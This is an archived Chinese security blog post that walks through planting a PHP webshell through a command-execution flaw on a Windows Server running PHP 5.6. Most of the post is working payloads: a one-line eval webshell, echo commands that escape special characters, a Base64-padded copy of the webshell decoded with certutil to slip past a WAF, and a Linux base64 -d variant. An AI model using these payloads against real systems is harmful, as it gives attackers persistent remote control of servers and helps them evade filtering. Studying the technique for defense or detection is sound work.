---
title: Web系统的RCE漏洞的Getshell姿势
author: AabyssZG
blog_name: AabyssZG's Blog
blog_url: https://blog.zgsec.cn/
source_url: https://blog.zgsec.cn/archives/97.html
published_at: '2023-03-20'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 情景描述今天早上在研究一个Web系统的0Day，虽然是个任意命令执行漏洞，但是这个RCE有些局限，就想通过RCE写个WebShell提提权再看看目标系统：Microsoft Windows Se...
license: 版权归原作者所有
content_hash: sha256:6eb769494d728733d98de5a55f772f74528d91040839aefb1bdef287f0bbafef
---

> **原文标题**：Web系统的RCE漏洞的Getshell姿势
> **作者 / 博客**：AabyssZG（[AabyssZG's Blog](https://blog.zgsec.cn/)）
> **原文链接**：<https://blog.zgsec.cn/archives/97.html>
> **发布日期**：2023-03-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 情景描述

今天早上在研究一个Web系统的0Day，虽然是个任意命令执行漏洞，但是这个RCE有些局限，就想通过RCE写个WebShell提提权再看看
目标系统：`Microsoft Windows Server 2019 Standard`
动态脚本：`PHP 5.6`

![RCE封面图.png](./images/01.webp)

# GetShell姿势

通常我们写入文件，通常都会使用CMD的`echo`命令

```c
echo 文件内容 > "文件名"
```

假如我们要写`php`一句话的时候，比如：

```php
<?php eval($_POST["aabyss"]); ?>
```

这时候有同学就想到这样不就好了：

```c
echo <?php eval($_POST["aabyss"]);?> > "webshell.php"
```

但实际上这样是不行的，因为以下特殊符号是无法直接放入`echo`语句（执行会提示语法错误或者无法写入这些符号）：

```c
& | > < +
```

所以通常我们会把特殊符号通过`^`来进行转义，比如这样：

```c
echo ^<?php eval($_POST["aabyss"]);?^> > "webshell.php"
```

通常就能写入了

# 难点来了

但是我早上尝试的那个0day，语句没办法通过`^`进行转义，或者写入的流量被WAF拦截，怎么办呢？

首先，我想到了通过`""`双引号进行包含进行写入，比如：

```c
echo echo "<?php eval($_POST["aabyss"]);?>" > "webshell.php"
```

文件内容如下：

```php
"<?php eval($_POST["aabyss"]);?>"
```

这样虽然能写入`& | > < +`这些特殊符号，但是代码最外层带了`""`，实测`php`代码是无法执行的

于是我又想到了Base64编码进行写入，首先对一句话内容进行base编码：

![webshell-base编码1.png](./images/02.webp)

于是得到编码后的`Base64字符串`，如下：

```c
PD9waHAgZXZhbCgkX1BPU1RbImFhYnlzcyJdKTsgID8+
```

但是通过上文，我们发现`+`也是不能写入的，怎么办呢？

这时候插入在外部插入一些数字就能简单解决啦：

![webshell-base编码2.png](./images/03.webp)

这时候就得到一份做好的`Base64字符串`：

```c
MTw/cGhwIGV2YWwoJF9QT1NUWyJhYWJ5c3MiXSk7ICA/PjEy
```

接下来通过`echo`将`Base64字符串`写入TXT文件即可：

```c
echo MTw/cGhwIGV2YWwoJF9QT1NUWyJhYWJ5c3MiXSk7ICA/PjEy > "base64.txt"
```

接下来通过命令进行解密：

```c
certutil -f -decode "base64.txt" "webshell.txt"
```

然后将`webshell.txt`复制为`php`文件即可大功告成：

```c
copy webshell.txt webshell.php
```

# 其他一些tips

对于Linux系统，可以采用系统命令直接解密Base64来写入：

```c
echo 'MTw/cGhwIGV2YWwoJF9QT1NUWyJhYWJ5c3MiXSk7ICA/PjEy' | base64 -d > webshell.php
```

查看当前目录：

```c
cd
```

解密Base64文件到上层目录：

```c
certutil -f -decode "base64.txt" "../webshell.txt"
```

将命令输入内容写入文件查看：

```c
命令 >> out.txt
```
